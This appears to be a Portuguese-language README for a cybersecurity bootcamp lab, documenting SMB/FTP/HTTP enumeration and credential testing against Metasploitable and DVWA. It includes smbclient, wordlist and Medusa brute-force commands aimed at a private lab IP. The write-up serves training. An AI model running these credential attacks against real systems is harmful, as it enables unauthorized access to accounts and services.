# Desafio DIO - Enumeração e Auditoria de Serviços

## Objetivo
Realizar atividades práticas de reconhecimento, enumeração e auditoria de credenciais em um ambiente de laboratório utilizando Kali Linux.

## Ambiente e ferramentas
- **Sistema:** Kali Linux
- **Laboratório:** Metasploitable / DVWA
- **Ferramentas:** smbclient, enum4linux e Medusa
- **Protocolos:** SMB, FTP e HTTP

## Atividades e comandos utilizados

### 1. Enumeração SMB

Identificação dos compartilhamentos disponíveis no servidor:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

### 2. Testes de credenciais SMB

Criação das wordlists:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Execução dos testes com Medusa:

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

### 3. Enumeração com enum4linux

Utilização do enum4linux para identificar usuários, grupos e informações do servidor SMB.

### 4. Testes de credenciais FTP

Criação da lista de senhas:

```bash
echo -e "123456\npassword\nnqwerty\nmsfadmin" > pass.txt
```

Execução dos testes:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

Teste de conexão FTP:

```bash
ftp 192.168.56.101
```

### 5. Testes HTTP - DVWA

Utilização do Medusa para testar combinações de credenciais na aplicação DVWA.

## Resultados
- Compartilhamentos SMB identificados.
- Usuários e grupos enumerados.
- Credenciais válidas identificadas no laboratório.
- Acesso FTP confirmado.
- Testes de autenticação HTTP realizados na DVWA.

## Evidências

As capturas de tela estão disponíveis na pasta [`image`](image/).

## Aprendizados
- Enumeração de serviços de rede.
- Utilização de ferramentas de auditoria.
- Funcionamento dos protocolos SMB, FTP e HTTP.
- Importância de senhas fortes e da proteção contra tentativas automatizadas de autenticação.

---

**Plataforma:** DIO.me  
**Área:** Cibersegurança

> Todos os testes foram realizados no meu computador, de uma maquina virtual para outra, para fins educacionais do bootcamp Santander - Cibersegurança do Zero a prática da DIO.me